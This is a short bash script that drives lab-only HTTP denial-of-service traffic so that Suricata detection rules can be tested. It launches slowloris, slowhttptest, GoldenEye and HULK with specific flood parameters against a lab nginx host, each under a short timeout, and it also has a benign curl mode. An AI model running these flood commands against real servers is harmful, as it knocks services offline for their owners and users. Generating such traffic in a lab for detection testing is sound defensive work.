#!/bin/bash
# Lab-only HTTP DoS generator for Suricata detection tests. Runs each real tool for a short, bounded
# time against one lab-internal nginx victim (198.51.100.2). Exits 0 on success.
set -u
MODE="${1:?}"; V="${2:?}"; T=/opt/tools
sleep 2
case "$MODE" in
  slowloris)   timeout 16 python3 $T/slowloris.py "$V" -p 80 -s 120 --sleeptime 2 ; rc=0 ;;   # gkbrk slowloris: "X-a: <n>" keepalive headers
  slowhttptest) timeout 22 slowhttptest -c 120 -H -i 2 -r 120 -t GET -u "http://$V/" -x 16 -p 3 -l 18 ; rc=0 ;;  # Referer: TESTING_PURPOSES_ONLY + X- headers
  goldeneye)   timeout 12 python3 $T/goldeneye.py "http://$V/" -w 2 -s 8 ; rc=0 ;;           # Cache-Control no-cache, random query, keep-alive
  hulk)        timeout 5 python2 $T/hulk.py "http://$V/" safe ; rc=0 ;;                                      # HULK flood: no-cache, random query, random UA
  benign)      for i in $(seq 1 8); do curl -s -o /dev/null --max-time 3 "http://$V/" ; curl -s -o /dev/null --max-time 3 "http://$V/index.html?page=$i" ; sleep 1 ; done ; rc=0 ;;
  *) echo "unknown $MODE" >&2; exit 2 ;;
esac
echo "http_driver mode=$MODE done"
exit ${rc:-0}
